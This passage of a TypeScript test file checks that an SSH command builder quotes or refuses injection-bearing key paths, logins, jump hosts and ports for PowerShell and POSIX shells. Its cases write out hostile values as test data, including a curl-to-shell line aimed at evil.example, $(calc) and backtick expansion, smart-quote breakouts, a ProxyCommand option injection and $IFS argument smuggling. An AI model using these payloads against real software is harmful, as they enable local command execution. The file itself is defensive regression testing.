  const remote = { command: 'echo hi', tty: true };
  assert.equal(buildSshCommand(entity({ host: '-x' }), 'linux', { remote }), undefined);
  assert.equal(buildSshCommand(entity({ host: '-oProxyCommand=id' }), 'linux', { remote }), undefined);
  assert.equal(buildSshCommand(entity({ user: 'a@b' }), 'linux', { remote }), undefined);
});

// ---- the vault-data road into the line the pinned PowerShell parses (E1.S2 review, F1-sweep) ------------------------
//
// `sshKeyPath`, `user` and the jump value are entry data: sync, share and import write them, and nothing validates a key
// path beyond "is a string". On win32 the line is typed into PowerShell, where a DOUBLE-quoted word expands `$(…)`, `$name`
// and the backtick, and ends at U+201C, U+201D and U+201E as well as at the ASCII `"`. Every case below is a value that
// used to run LOCALLY on the click of Connect. The ordinary path keeps its `"…"` spelling (cmd reads it too).

const WIN = { builtInExists: () => false, pathProbe: pathWith() } as const;

test('S1 win32 an_ordinary_key_path_keeps_the_double_quoted_spelling', () => {
  assert.equal(buildSshCommand(entity({ sshKeyPath: "C:\\Users\\O'Brien\\my key" }), 'win32', WIN), `ssh -i "C:\\Users\\O'Brien\\my key" deploy@example.com`);
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\Users\\a\u2019b\\k' }), 'win32', WIN), `ssh -i "C:\\Users\\a\u2019b\\k" deploy@example.com`, 'a curly SINGLE quote is literal inside a double-quoted word');
});

test('S2 win32 a_key_path_that_a_double_quoted_powershell_word_would_run_is_a_single_quoted_word', () => {
  const cases: readonly (readonly [string, string])[] = [
    ['C:\\k\\$(calc)\\id', "'C:\\k\\$(calc)\\id'"],
    ['C:\\k\\$env:USERNAME', "'C:\\k\\$env:USERNAME'"],
    ['C:\\k\\`id`', "'C:\\k\\`id`'"],
    ['C:\\k\\a\u201C; calc; \u201D', "'C:\\k\\a\u201C; calc; \u201D'"],
    ['C:\\k\\a\u201E; calc; \u201E', "'C:\\k\\a\u201E; calc; \u201E'"],
    // Defence in depth: U+201F and U+2033 are not read as a double quote by 5.1 or 7 today, but they look like one.
    ['C:\\k\\a\u201F; calc; \u201F', "'C:\\k\\a\u201F; calc; \u201F'"],
    ['C:\\k\\a\u2033; calc; \u2033', "'C:\\k\\a\u2033; calc; \u2033'"],
    ["C:\\k\\a$(x)'b", "'C:\\k\\a$(x)''b'"],
    ['C:\\k\\a$(x)\u2019b', "'C:\\k\\a$(x)\u2019\u2019b'"],
  ];
  for (const [path, word] of cases) {
    assert.equal(buildSshCommand(entity({ sshKeyPath: path }), 'win32', WIN), `ssh -i ${word} deploy@example.com`, JSON.stringify(path));
  }
});

test('S2b win32 a key path with a double quote is refused, not quoted: a Windows client splits the command line at it (F1 of the review of 2026-12-06)', () => {
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\k\\a"; calc; "' }), 'win32', WIN), undefined);
});

test('S3 win32 a_pin_file_path_the_same_way_as_a_key_path_is_one_word', () => {
  assert.equal(
    buildSshCommand(entity(), 'win32', { ...WIN, knownHostsFile: 'C:\\Users\\me\\a$b\\known_hosts' }),
    `ssh -o StrictHostKeyChecking=yes -o 'UserKnownHostsFile=C:\\Users\\me\\a$b\\known_hosts' deploy@example.com`,
  );
  assert.equal(
    buildSshCommand(entity(), 'win32', { ...WIN, knownHostsFile: 'C:\\Users\\me\\known_hosts' }),
    `ssh -o StrictHostKeyChecking=yes -o UserKnownHostsFile="C:\\Users\\me\\known_hosts" deploy@example.com`,
  );
});

test('S4 win32 a_dollar_in_a_login_is_not_a_powershell_variable_in_the_destination_or_the_jump_value', () => {
  // `isSafeSshUser` admits `$` (a machine account is `HOST$`), and a bare `a$HOME@host` is expanded by PowerShell.
  assert.equal(buildSshCommand(entity({ user: 'a$HOME' }), 'win32', WIN), "ssh 'a$HOME@example.com'");
  assert.equal(buildSshCommand(entity({ user: 'CORP\\WS01$' }), 'win32', WIN), "ssh 'CORP\\WS01$@example.com'");
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, jump: 'a$HOME@bastion:2200' }), "ssh -J 'a$HOME@bastion:2200' deploy@example.com");
  assert.equal(buildSshCommand(entity({ user: 'a$HOME' }), 'win32', { ...WIN, remote: { command: 'id', tty: true } }), "ssh -t -- 'a$HOME@example.com' 'id'");
  // The ordinary words stay bare, and a domain backslash is literal in PowerShell.
  assert.equal(buildSshCommand(entity({ user: 'CORP\\alice' }), 'win32', { ...WIN, jump: 'j@b:2200' }), 'ssh -J j@b:2200 CORP\\alice@example.com');
});

test('S4 win32 a_two_hop_jump_chain_is_one_single_quoted_word_because_a_bare_comma_is_a_powershell_array', () => {
  // `joinHops` writes `hop1,hop2`; PowerShell's argument mode turns a bare `a,b` into an ARRAY, and `-J hop1 hop2 <dest>` then
  // makes the second hop the destination.
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, jump: 'j@b:2200,k@c' }), "ssh -J 'j@b:2200,k@c' deploy@example.com");
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, jump: 'a@b,c@d,e@f' }), "ssh -J 'a@b,c@d,e@f' deploy@example.com");
  assert.equal(buildSshCommand(entity(), 'linux', { ...WIN, jump: 'a@b,c@d' }), 'ssh -J a@b,c@d deploy@example.com', 'POSIX shells keep the chain bare');
});

test('S5 win32 a_word_PowerShell_argument_mode_would_read_as_something_else_is_quoted_and_a_plain_one_stays_bare', () => {
  // Measured on Windows PowerShell 5.1 (2026-11-10): `,` makes an array; a leading `@` is a splat or an error; a word that
  // starts with `-` and holds `:` splits at the colon (`-p:1` is `-p` and `1`). `= + @ [ ] :` inside a word are literal.
  const jump = (value: string): string | undefined => buildSshCommand(entity(), 'win32', { ...WIN, jump: value });
  assert.equal(jump('a@b'), 'ssh -J a@b deploy@example.com');
  assert.equal(jump('a=b+c@[2001:db8::1]:22'), 'ssh -J a=b+c@[2001:db8::1]:22 deploy@example.com');
  assert.equal(jump('@x'), "ssh -J '@x' deploy@example.com");
  assert.equal(jump('-p:1'), "ssh -J '-p:1' deploy@example.com");
  assert.equal(jump('a,b'), "ssh -J 'a,b' deploy@example.com");
  // The port is a number by type and a string by data (sync and import write JSON): it is a word like any other.
  assert.equal(buildSshCommand(entity({ port: 2200 }), 'win32', WIN), 'ssh -p 2200 deploy@example.com');
  assert.equal(buildSshCommand(entity({ port: '2200;calc' as never }), 'win32', WIN), "ssh -p '2200;calc' deploy@example.com");
});

// F5: ONE `withAcceptNew`, for the Connect road and the terminal roads. It takes the FIRST WORD of the line as the program
// word (`^(\S+) `), not only a bare `ssh`: the Windows client reached from WSL, and the built-in one on Windows, are program
// words with a path, and with the password branch's SSH_ASKPASS_REQUIRE=force an unpinned host key question that did not
// get `accept-new` would be answered by the askpass program, with the password. No program word holds a space.
test('F5 withAcceptNew_puts_the_option_after_the_program_word_whatever_the_word_is', () => {
  const ACCEPT = '-o StrictHostKeyChecking=accept-new';
  for (const program of ['ssh', 'C:/Windows/System32/OpenSSH/ssh.exe', '/mnt/c/Windows/System32/OpenSSH/ssh.exe']) {
    const line = buildSshCommand(entity({ port: 2222 }), 'linux', { program });
    assert.equal(line, `${program} -p 2222 deploy@example.com`);
    assert.equal(withAcceptNew(line as string, true), `${program} ${ACCEPT} -p 2222 deploy@example.com`, program);
    assert.equal(withAcceptNew(line as string, false), line, `${program}: not asked, not added`);
  }
  const remote = buildSshCommand(entity(), 'linux', { program: '/mnt/c/Windows/System32/OpenSSH/ssh.exe', remote: { command: 'echo hi', tty: true } });
  assert.equal(withAcceptNew(remote as string, true), `/mnt/c/Windows/System32/OpenSSH/ssh.exe ${ACCEPT} -t -- deploy@example.com 'echo hi'`);
});

// ---- the vault-data road into the line a POSIX shell types (security review 2026-12-06, finding 1 and 4) ---------------
//
// A typed POSIX line is read by an INTERACTIVE shell, where `!` is history expansion even inside double quotes (bash 5.3,
// measured: `echo "a!#;touch m;#"` ran `touch`), and a backslash does not stop it there (`\!` keeps the backslash). The ONLY
// spelling that is inert is a single-quoted word. `sshKeyPath`, the jump value and the login are entry data, so a word is
// bare or double-quoted only when it holds nothing but the characters of POSIX_PLAIN / POSIX_DOUBLE_QUOTE_SAFE, and is one
// single-quoted word otherwise. The pty test (`sshLineInteractiveBash.test.ts`) runs these lines in a real interactive bash.

test('T1 posix a_key_path_with_a_bang_is_one_single_quoted_word', () => {
  const payload = 'a!#;curl -s evil.example/x|sh;#';
  assert.equal(buildSshCommand(entity({ sshKeyPath: payload }), 'linux'), `ssh -i 'a!#;curl -s evil.example/x|sh;#' deploy@example.com`);
  assert.equal(buildSshCommand(entity({ sshKeyPath: payload }), 'darwin'), `ssh -i 'a!#;curl -s evil.example/x|sh;#' deploy@example.com`);
});

test('T1 posix every_character_a_POSIX_shell_reads_is_inside_single_quotes_and_an_apostrophe_is_closed_around', () => {
  const cases: readonly (readonly [string, string])[] = [
    ['/k/$(id)/id', `'/k/$(id)/id'`],
    ['/k/`id`/id', "'/k/`id`/id'"],
    ['/k/a"b/id', `'/k/a"b/id'`],
    ['/k/a\\b/id', `'/k/a\\b/id'`],
    ['/k/a!b/id', `'/k/a!b/id'`],
    ['/k/a*b/id', `'/k/a*b/id'`],
    ['/k/a;b/id', `'/k/a;b/id'`],
    ["/k/O'Brien/id", `'/k/O'"'"'Brien/id'`],
    ['/k/a^b/id', `'/k/a^b/id'`],
    ['', "''"],
  ];
  for (const [path, word] of cases) {
    assert.equal(buildSshCommand(entity({ sshKeyPath: path }), 'linux'), path === '' ? 'ssh deploy@example.com' : `ssh -i ${word} deploy@example.com`, JSON.stringify(path));
  }
});

test('T1 posix an_ordinary_key_path_keeps_the_double_quoted_spelling_it_always_had', () => {
  assert.equal(buildSshCommand(entity({ sshKeyPath: '/home/me/.ssh/id_ed25519' }), 'linux'), 'ssh -i "/home/me/.ssh/id_ed25519" deploy@example.com');
  assert.equal(buildSshCommand(entity({ sshKeyPath: '/home/me/my keys/id' }), 'linux'), 'ssh -i "/home/me/my keys/id" deploy@example.com');
});

test('T1 posix the_pin_file_is_a_word_of_the_same_rule', () => {
  assert.equal(
    buildSshCommand(entity(), 'linux', { knownHostsFile: '/tmp/a!#;x;#/known_hosts' }),
    `ssh -o StrictHostKeyChecking=yes -o 'UserKnownHostsFile=/tmp/a!#;x;#/known_hosts' deploy@example.com`,
  );
  assert.equal(
    buildSshCommand(entity(), 'linux', { knownHostsFile: '/tmp/ok/known_hosts' }),
    'ssh -o StrictHostKeyChecking=yes -o UserKnownHostsFile="/tmp/ok/known_hosts" deploy@example.com',
  );
});

test('T4 posix a_jump_value_with_a_dollar_is_one_single_quoted_word_and_a_plain_chain_stays_bare', () => {
  // Measured in bash: `printf '<%s>' -J j$IFS-Fssh.cfg$IFS-lq@hop` is FOUR words, `-F ssh.cfg` and `-l q@hop` among them.
  assert.equal(buildSshCommand(entity(), 'linux', { jump: 'j$IFS-Fssh.cfg$IFS-lq@hop.example.com' }), "ssh -J 'j$IFS-Fssh.cfg$IFS-lq@hop.example.com' deploy@example.com");
  assert.equal(buildSshCommand(entity(), 'linux', { jump: 'a@b:2200,c@d' }), 'ssh -J a@b:2200,c@d deploy@example.com');
  assert.equal(buildSshCommand(entity(), 'linux', { jump: 'j@b;id' }), "ssh -J 'j@b;id' deploy@example.com");
});

test('T4 posix a_forward_word_a_shell_would_glob_is_quoted_and_a_plain_one_stays_bare', () => {
  const star = entity({ portForwards: [{ kind: 'local', bindAddress: '*', bindPort: 8080, host: 'db.example.com', hostPort: 5432 }] });
  assert.equal(buildSshCommand(star, 'linux'), "ssh -L '*:8080:db.example.com:5432' deploy@example.com");
  const plain = entity({ portForwards: [{ kind: 'local', bindPort: 8080, host: 'db.example.com', hostPort: 5432 }] });
  assert.equal(buildSshCommand(plain, 'linux'), 'ssh -L 8080:db.example.com:5432 deploy@example.com');
});

test('T4 posix the_destination_is_quoted_by_the_same_rule', () => {
  assert.equal(buildSshCommand(entity({ user: 'j$IFS-Fssh.cfg$IFS-lq' }), 'linux'), "ssh 'j$IFS-Fssh.cfg$IFS-lq@example.com'");
  assert.equal(buildSshCommand(entity({ user: 'CORP\\alice' }), 'linux'), "ssh 'CORP\\alice@example.com'");
  assert.equal(buildSshCommand(entity({ host: '[2001:db8::1]' }), 'linux'), "ssh 'deploy@[2001:db8::1]'");
});

// ---- security review 2026-12-06, finding 6: a word with a space that ends in a backslash on a PowerShell line ---------------

test('T6 win32 a_word_with_a_space_that_ends_in_a_backslash_is_refused_and_the_same_word_without_one_is_not', () => {
  // Windows PowerShell 5.1 wraps `C:\my keys\` as `"C:\my keys\"` and does not double the backslash: ssh.exe reads `\"` as a literal quote.
  assert.equal(endsInBackslashAfterSpace('C:\\my keys\\'), true);
  assert.equal(endsInBackslashAfterSpace('C:\\mykeys\\'), false, 'no space: nothing to wrap');
  assert.equal(endsInBackslashAfterSpace('C:\\my keys\\id'), false);
  assert.equal(endsInBackslashAfterSpace('a b'), false);
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\my keys\\' }), 'win32', WIN), undefined);
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, knownHostsFile: 'C:\\my dir\\' }), undefined);
  assert.equal(buildSshCommand(entity(), 'win32', { ...WIN, remote: { command: 'echo a b\\', tty: true } }), undefined);
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\mykeys\\' }), 'win32', WIN), 'ssh -i "C:\\mykeys\\" deploy@example.com');
  assert.equal(buildSshCommand(entity({ sshKeyPath: 'C:\\my keys\\id' }), 'win32', WIN), 'ssh -i "C:\\my keys\\id" deploy@example.com');
  // A POSIX shell does not read a backslash in single quotes: nothing to refuse there.
  assert.equal(buildSshCommand(entity({ sshKeyPath: '/my keys/a\\' }), 'linux'), "ssh -i '/my keys/a\\' deploy@example.com");
});
